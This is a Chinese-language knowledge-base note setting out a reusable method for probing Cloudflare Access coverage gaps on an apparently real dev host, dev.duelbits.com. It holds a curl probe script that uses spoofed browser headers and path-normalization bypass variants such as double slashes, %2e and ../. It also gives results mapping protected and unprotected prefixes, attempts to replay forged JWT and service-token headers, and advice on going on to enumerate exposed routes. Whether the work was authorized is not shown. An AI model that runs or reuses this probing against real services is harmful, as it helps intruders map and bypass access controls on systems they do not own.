# Cloudflare Access 前缀漏配（dev 环境）——可复用探测法

## 前置
- dev/preprod 主机名（本例 dev.duelbits.com）；直连 curl --noproxy '*'
- 固定浏览器指纹头（Access 对缺失 sec-ch-ua 的请求可能走不同分支）：
  -H 'sec-ch-ua: "Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"'
  -H 'sec-ch-ua-mobile: ?0' -H 'sec-ch-ua-platform: "Windows"'
  -H 'Origin: https://<host>' -H 'Accept-Language: en-US,en;q=0.9'

## 探测脚本
U="$ARTEX_UA"
H=(-H 'sec-ch-ua: "Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"' \
   -H 'sec-ch-ua-mobile: ?0' -H 'sec-ch-ua-platform: "Windows"' \
   -H 'Origin: https://dev.duelbits.com' -H 'Accept-Language: en-US,en;q=0.9')
probe(){ local name="$1" url="$2" meth="${3:-GET}"
  local out; out=$(curl -sS --noproxy '*' --path-as-is -A "$U" -X "$meth" "${H[@]}" \
      -D h.txt -o b.txt -w '%{http_code}|%{size_download}' --max-time 20 "$url")
  local acc="no"; grep -qi '^location: https://duelbits.cloudflareaccess.com' h.txt && acc="ACCESS302"
  echo "[$name] $meth $out $acc"; sleep 0.6; }
for p in /auth/token /auth/token/ //auth/token /auth//token /auth/./token /auth/%2e/token \
         /auth/token%2f /AUTH/token /auth/TOKEN /auth/token.js /auth/../auth/token /auth/zzzznonexist; do
  probe "$p" "https://dev.duelbits.com$p" GET; done
probe "/auth/token POST" "https://dev.duelbits.com/auth/token" POST
for p in /ws/config/levels '/gs/socket.io/?EIO=4&transport=polling' /manifest.json /assets/; do
  probe "$p" "https://dev.duelbits.com$p" GET; done

## 实测结果
/auth/token, /auth/token/, //auth/token, /auth//token, /auth/./token, /auth/%2e/token,
/auth/token%2f, /AUTH/token, /auth/TOKEN, /auth/token.js, /auth/token/.,
/auth/../auth/token, /auth/token POST   => 全部 302|143 ACCESS302
/auth/zzzznonexist                      => 302|143 ACCESS302  <-- 路径不存在也被拦 => 匹配的是前缀不是真实路由
/ws/config/levels                       => 302|143 ACCESS302
/gs/socket.io/?EIO=4&transport=polling  => 302|143 ACCESS302
/manifest.json                          => 200|1087
/assets/                                => 200|76719  <-- 未被 Access 覆盖，SPA 外壳

=> 覆盖清单 ≈ {/auth/, /ws/, /gs/}；302 vs 200 的差异本身就是 Access 覆盖表预言机，
   覆盖表外的任何路径（含后续新增的内部/调试接口）都直接放行。

## 确认不是 JWT 伪造，而是覆盖缺口
- GET /.well-known/cloudflare-access-protected-resource/auth/token
  200 {"resource":"https://dev.duelbits.com/auth/token","protected":true,"team_domain":"duelbits.cloudflareaccess.com",...}
- GET /cdn-cgi/access/certs => 200（可拿公钥，无私钥）
- 重放 meta JWT：CF-Access-Jwt-Assertion / CF_Authorization cookie / CF_AppSession / 伪 service-token 头
  => 一律 302|143（accessLoc=1）
- Host: duelbits.com 打在 dev 上 => 403|553；http:// => 301|167；http1.1 与 http2 表现一致

## 判据 / 常见坑
- 成立：覆盖表外路径 200 且内容为该环境真实响应；覆盖表内一律 302→<team>.cloudflareaccess.com
- 假阴性：不带头或代理回源时可能全 302/全 200，务必固定头集合再比；走平台 mitm 常 TLS EOF
- 缺口本身不等于泄露，需继续枚举覆盖表外前缀下的真实业务路由
- 同模式参见 kb#880（Django /static/ /media/ 未覆盖）；本例为不同产品的独立实例